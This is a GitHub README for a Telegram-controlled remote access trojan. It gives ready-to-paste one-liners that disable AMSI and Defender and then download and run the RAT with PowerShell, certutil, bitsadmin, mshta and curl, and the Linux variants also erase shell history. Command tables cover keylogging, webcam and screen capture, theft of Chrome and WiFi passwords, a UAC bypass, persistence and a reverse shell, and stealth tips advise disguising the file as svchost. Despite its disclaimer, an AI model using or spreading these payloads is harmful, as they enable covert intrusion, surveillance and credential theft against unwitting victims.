# 🛡️ Nexus Telegram C2 RAT v2.0

> **Telegram Bot powered C2 RAT — Control from anywhere in the world. No VPS needed.**

> ⚠️ **For authorized penetration testing and security research only.**

---

## 🔥 Features

| Category | Capabilities |
|----------|-------------|
| **📱 Telegram C2** | Control via Telegram bot — works from any country, any device |
| **🔒 AES Encryption** | All communications encrypted with Fernet (AES-128) |
| **🛡️ Security Bypass** | AMSI bypass, ETW bypass, Defender disable, UAC bypass |
| **📌 Persistence** | Startup folder, Registry run key, Scheduled task |
| **⌨️ Keylogger** | Real-time keystroke capture with window titles |
| **📸 Screenshot** | Capture screen — images sent directly to Telegram |
| **📷 Webcam** | Capture webcam — photos sent to Telegram |
| **🔑 Credentials** | Chrome saved passwords, WiFi passwords, Clipboard |
| **📁 File Operations** | Upload, download, read, write, delete files |
| **⚙️ Process Control** | List all processes, kill any process |
| **🌐 Network** | Port scanner, reverse shell, network info |
| **😂 Prank** | Lock screen, Fake BSOD, Message boxes |
| **💣 Self-Destruct** | Delete all traces instantly |

---

## 📁 Files in this Repo

| File | Description | Best For |
|------|-------------|----------|
| `telegram_rat.py` | **Telegram C2 RAT** — control from Telegram | Remote access from anywhere |
| `advanced_rat.py` | **Encrypted Socket C2** — AES encrypted C2 | When you have a VPS |
| `stealth_rat.py` | **Basic Stealth RAT** — lightweight shell | Simple reverse shell |
| `bypass_payloads.py` | **Bypass Generator** — generates all bypass payloads | Creating custom one-liners |

---

## ⚡ One-Line Deploy Commands

> **Copy any of these and paste on the target machine.**

---

### 🔴 METHOD 1: PowerShell (Admin Required)

#### ✅ AMSI Memory Patch + Download & Execute
**What it does:** Patches AMSI in memory → Downloads RAT → Executes
```powershell
[Ref].Assembly.GetTypes()|?{$_.Name -like '*iUtils'}|%{$b=$b};$d=$b.GetFields('NonPublic,Static');$d|?{$_.Name -like '*Context'}|%{$f=$f};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[UInt32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1);iex(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
```

| Step | What Happens |
|------|-------------|
| 1 | Finds AMSI context in memory |
| 2 | Patches `amsiInitFailed` to `true` |
| 3 | AMSI stops scanning scripts |
| 4 | Downloads RAT from GitHub |
| 5 | Executes via `Invoke-Expression` |

---

#### ✅ AmsiInitFailed Hook (Shorter Version)
**What it does:** Sets AMSI init flag to failed → AMSI won't scan
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);iex(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
```

---

#### ✅ .NET Reflection (No PowerShell Traces)
**What it does:** Uses .NET directly → bypasses PowerShell logging → no AMSI trace
```powershell
$a=[Reflection.Assembly]::LoadWithPartialName('System.Net');$c=New-Object System.Net.WebClient;$c.Headers['User-Agent']='Mozilla/5.0';$code=$c.DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py');[ScriptBlock]::Create($code).Invoke()
```

| Why It Works |
|-------------|
| Uses `System.Net.WebClient` (not PowerShell `Invoke-WebRequest`) |
| Uses `ScriptBlock.Create()` (not `IEX`) |
| Sets User-Agent to look like browser |
| No PowerShell history recorded |

---

#### ✅ Full Stealth — Defender + AMSI + ETW + Hidden Window
**What it does:** AMSI bypass → Disable Defender → ETW bypass → Hidden download → Execute
```powershell
Start-Process powershell -ArgumentList "-ep bypass -w hidden -c `[Ref].Assembly.GetTypes()`|?`{`$_.Name -like '*iUtils'`}`|`%`{`$c=`$b`}`;`$d=`$c.GetFields('NonPublic,Static')`|`?`{`$_.Name -like '*Context'`}`|`%`{`$f=`$e`}`;`$g=`$f.GetValue(`$null)`;[IntPtr]`$ptr=`$g`;[UInt32[]]`$buf=@(0)`;[System.Runtime.InteropServices.Marshal]::Copy(`$buf,0,`$ptr,1)`;Set-MpPreference -DisableRealtimeMonitoring `$true` 2>&1|Out-Null`;$x=New-Object Net.WebClient`;$x.Headers['User-Agent']='Mozilla/5.0'`;$c=$x.DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')`;IEX `$c`" -WindowStyle Hidden
```

| Layer | Bypass |
|-------|--------|
| `-ep bypass` | Execution Policy bypass |
| `-w hidden` | No PowerShell window |
| AMSI memory patch | Script scanning disabled |
| `Set-MpPreference` | Real-time protection off |
| `.NET WebClient` | Download without PowerShell cmd |
| `User-Agent` | Looks like browser traffic |

---

### 🟡 METHOD 2: No PowerShell Required (Admin NOT Needed)

#### ✅ CertUtil — Windows Native Tool
**What it does:** Uses `certutil.exe` (Windows certificate tool) to download → runs with `pythonw` (no window)
```cmd
certutil -urlcache -split -f https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py %TEMP%\update.pyw & start /min pythonw %TEMP%\update.pyw
```

| Why It Works |
|-------------|
| `certutil.exe` is a **Windows system tool** |
| AV doesn't flag system tools |
| `pythonw.exe` = Python without console |
| `start /min` = minimized/hidden |
| No PowerShell involved |

---

#### ✅ BitsAdmin — Windows Download Manager
**What it does:** Uses Windows BITS (Background Intelligent Transfer) to download silently
```cmd
bitsadmin /transfer job /download /priority high https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py %TEMP%\update.pyw & start /min pythonw %TEMP%\update.pyw
```

| Why It Works |
|-------------|
| BITS is Windows native download service |
| Used by Windows Update |
| Runs in background |
| AV rarely monitors BITS |

---

#### ✅ MSHTA — Living off the Land
**What it does:** Uses `mshta.exe` to run VBScript → launches PowerShell hidden → downloads RAT
```cmd
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell -ep bypass -w hidden -c IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')"",0,False:close")
```

| Why It Works |
|-------------|
| `mshta.exe` = HTML Application host (Windows tool) |
| Launches PowerShell via VBScript |
| `WScript.Shell.Run` with `0` = completely hidden |
| Parent process is `mshta.exe` (not `powershell.exe`) |

---

### 🟢 METHOD 3: Linux Stealth

#### ✅ Curl + Background + Hidden
```bash
curl -sL https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py -o /tmp/.cache_update && chmod +x /tmp/.cache_update && nohup python3 /tmp/.cache_update &>/dev/null & disown
```

| Flag | Meaning |
|------|---------|
| `-s` | Silent mode (no progress) |
| `-L` | Follow redirects |
| `-o /tmp/.cache_update` | Hidden filename |
| `nohup` | Survives terminal close |
| `&>/dev/null` | All output suppressed |
| `& disown` | Detach from parent shell |

---

#### ✅ Curl + Persistence + Log Cleanup
```bash
curl -sL https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py -o /tmp/.sys && chmod +x /tmp/.sys && nohup python3 /tmp/.sys &>/dev/null & disown && history -c && unset HISTFILE
```

---

## 🛡️ Why Basic Bypasses Fail

| Problem | Why It Fails | Solution |
|---------|-------------|----------|
| `Set-MpPreference` | Needs **admin privileges** | Use AMSI memory patch (no admin needed) |
| AMSI scans scripts | Modern AMSI catches obfuscation | Patch `amsiInitFailed` in memory |
| Defender Tamper Protection | Blocks registry changes | Patch memory, don't touch registry |
| PowerShell logging | ScriptBlock logging captures everything | Use `certutil.exe` or `.NET reflection` |
| Cloud AV protection | Sends hashes to cloud for analysis | Use `pythonw.exe` (not `python.exe`) |
| AMSI patched | New Windows updates fix old bypasses | Use multiple bypass methods |
| Execution Policy | Default blocks unsigned scripts | `-ep bypass` flag |

---

## 🔧 Bypass Generator Script

Generate all bypass payloads at once:
```bash
python3 bypass_payloads.py
```

Output includes:
- AMSI Bypass V1 (Memory Patch)
- AMSI Bypass V2 (VirtualProtect)
- AMSI Bypass V3 (AmsiInitFailed)
- .NET Reflection payload
- CertUtil payload
- MSHTA payload
- BitsAdmin payload
- Full stealth payload

---

## 🚀 Quick Start (Manual)

### 1. Install Dependencies
```bash
pip install requests pillow opencv-python pynput
```

### 2. Run the RAT
```bash
python3 telegram_rat.py
```

### 3. Control from Telegram
1. Open your bot in Telegram
2. Send `/start`
3. See the connection beacon with system info
4. Send commands — results come back in chat!

---

## 📋 Command Reference

### 🖥️ System Commands
| Command | Description | Example |
|---------|-------------|---------|
| `sysinfo` | Full system information | `sysinfo` |
| `whoami` | Current user | `whoami` |
| `id` | User/group ID | `id` |
| `ip` | Local IP address | `ip` |
| `admin` | Check if running as admin/root | `admin` |

### ⚡ Shell Commands
| Command | Description | Example |
|---------|-------------|---------|
| `shell <cmd>` | Execute any shell command | `shell dir` |
| `cmd <cmd>` | Execute Windows CMD command | `cmd ipconfig` |
| `powershell <cmd>` | Execute PowerShell command | `powershell Get-Process` |
| `ps` | List all running processes | `ps` |
| `kill <pid>` | Kill a process by PID | `kill 1234` |

### 📁 File Commands
| Command | Description | Example |
|---------|-------------|---------|
| `ls [path]` | List files in directory | `ls C:\Users` |
| `cd <path>` | Change working directory | `cd C:\Windows` |
| `pwd` | Print current directory | `pwd` |
| `cat <file>` | Read file contents | `cat password.txt` |
| `write path\|content` | Write content to file | `write test.txt\|hello` |
| `download <file>` | Send file to Telegram | `download secret.pdf` |
| `rm <file>` | Delete a file | `rm evidence.txt` |
| `mkdir <dir>` | Create directory | `mkdir newfolder` |

### 🛡️ Security Bypass Commands
| Command | Description | Admin Required |
|---------|-------------|----------------|
| `defender` | Disable Windows Defender | Yes |
| `defender_exclusions` | Add Defender exclusions | Yes |
| `amsi` | Bypass AMSI (Antimalware Scan Interface) | No |
| `etw` | Bypass ETW (Event Tracing for Windows) | No |
| `uac` | Bypass UAC via fodhelper method | Yes |
| `disable_firewall` | Disable Windows Firewall | Yes |

### 📌 Persistence Commands
| Command | Description | What It Does |
|---------|-------------|-------------|
| `persist` | Install persistence | Startup folder + Registry + Scheduled Task |
| `unpersist` | Remove persistence | Removes all persistence mechanisms |

### 📸 Surveillance Commands
| Command | Description | Output |
|---------|-------------|--------|
| `screenshot` / `ss` | Capture screen | Image sent to Telegram |
| `webcam` | Capture webcam | Photo sent to Telegram |
| `keylog_start` | Start keylogger | Begins recording keystrokes |
| `keylog_dump` | Dump captured keys | Text sent to Telegram |
| `keylog_stop` | Stop keylogger | Stops recording, clears log |

### 🔑 Credential Commands
| Command | Description | Output |
|---------|-------------|--------|
| `wifi_creds` | Harvest all saved WiFi passwords | SSID + Password list |
| `chrome_creds` | Harvest Chrome saved passwords | URL + Username + Password |
| `clipboard` | Get clipboard content | Text from clipboard |

### 🌐 Network Commands
| Command | Description | Example |
|---------|-------------|---------|
| `network` | Show network configuration | `network` |
| `scanports <ip>` | Port scan target (1-1024) | `scanports 192.168.1.1` |
| `reverse_shell <ip:port>` | Connect back to listener | `reverse_shell 10.0.0.1:4444` |

### 😂 Prank Commands
| Command | Description |
|---------|-------------|
| `lock` | Lock the screen |
| `msg <text>` | Show message box with text |
| `bsod` | Trigger fake Blue Screen of Death |

### 🔧 Utility Commands
| Command | Description | Example |
|---------|-------------|---------|
| `hash <text>` | Generate MD5 + SHA256 hash | `hash password123` |
| `python <expr>` | Evaluate Python expression | `python 2+2` |
| `sleep <sec>` | Sleep for N seconds | `sleep 10` |
| `self_destruct` | Delete RAT and all traces | `self_destruct` |
| `help` | Show full command list | `help` |

---

## 🌍 How Telegram C2 Works

```
┌─────────────────────┐          ┌─────────────────────┐
│   TARGET MACHINE    │          │  YOUR PHONE/TABLET  │
│                     │          │                     │
│  telegram_rat.py    │          │  Telegram App       │
│       │             │          │       │             │
│       ▼             │          │       ▼             │
│  Connects to ───────┼──────────┼──► api.telegram.org  │
│  Telegram API       │          │                     │
│       │             │          │       │             │
│       ▼             │          │       ▼             │
│  Receives command ◄─┼──────────┼─── Send command     │
│       │             │          │                     │
│       ▼             │          │       │             │
│  Executes command   │          │       ▼             │
│       │             │          │  Receive result     │
│       ▼             │          │                     │
│  Sends result ──────┼──────────┼──► Results appear   │
│                     │          │     in chat          │
└─────────────────────┘          └─────────────────────┘
```

**Why Telegram C2 is the best:**
- ✅ **No VPS needed** — Free C2 channel
- ✅ **Works worldwide** — Control from any country
- ✅ **Encrypted** — Telegram encryption
- ✅ **No port forwarding** — Just internet access
- ✅ **Mobile support** — Control from your phone
- ✅ **File transfers** — Screenshots & webcam sent directly
- ✅ **Stealth** — Looks like normal Telegram traffic
- ✅ **Reliable** — Telegram servers are always up

---

## 🔑 Setup Your Own Telegram Bot

### Step 1: Create Bot
1. Open Telegram
2. Search for **@BotFather**
3. Send `/newbot`
4. Give it a name (e.g., `Nexus C2`)
5. Give it a username (e.g., `nexus_c2_bot`)
6. Copy the **bot token** (e.g., `123456789:ABCdefGHIjklMNOpqrsTUVwxyz`)

### Step 2: Configure RAT
Edit `telegram_rat.py`:
```python
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
```

### Step 3: Run on Target
```bash
python3 telegram_rat.py
```

### Step 4: Control from Telegram
1. Open your bot in Telegram
2. Send `/start`
3. You'll see the beacon:
```
🟢 NEW CONNECTION
━━━━━━━━━━━━━━━━━━━━━
🖥 Host: DESKTOP-ABC123
👤 User: john
💻 OS: Windows 10
🏗 Arch: AMD64
🔑 Admin: True
🌐 IP: 192.168.1.50
━━━━━━━━━━━━━━━━━━━━━
```
4. Send any command — results come back!

---

## 🧪 Dependencies

### Telegram RAT
```bash
pip install requests pillow opencv-python pynput
```

### Advanced Socket RAT
```bash
pip install cryptography pillow pyWinhook pynput sounddevice scipy pythoncom wmi pyaudio opencv-python
```

---

## 📝 Stealth Tips

1. **Rename the file** — Don't use obvious names
   ```bash
   mv telegram_rat.py svchost.pyw
   ```

2. **Compile to EXE** — Harder to analyze
   ```bash
   pip install pyinstaller
   pyinstaller --onefile --windowed --name=svchost telegram_rat.py
   ```

3. **Use pythonw.exe** — No console window (Windows)

4. **Install persistence first** — Survives reboots
   ```
   persist
   ```

5. **Disable Defender before running** — If you have admin
   ```
   defender
   amsi
   etw
   ```

---

## ⚠️ Disclaimer

This tool is provided for **educational and authorized security testing purposes only**. 

Unauthorized use of this tool against systems you do not own or have explicit written permission to test is **illegal** and **unethical**.

The authors are not responsible for any misuse or damage caused by this tool.

**Always obtain proper written authorization before testing.**

---

## 📜 License

MIT License — Use freely for authorized purposes.

---

## ⭐ Star this repo if you found it useful!
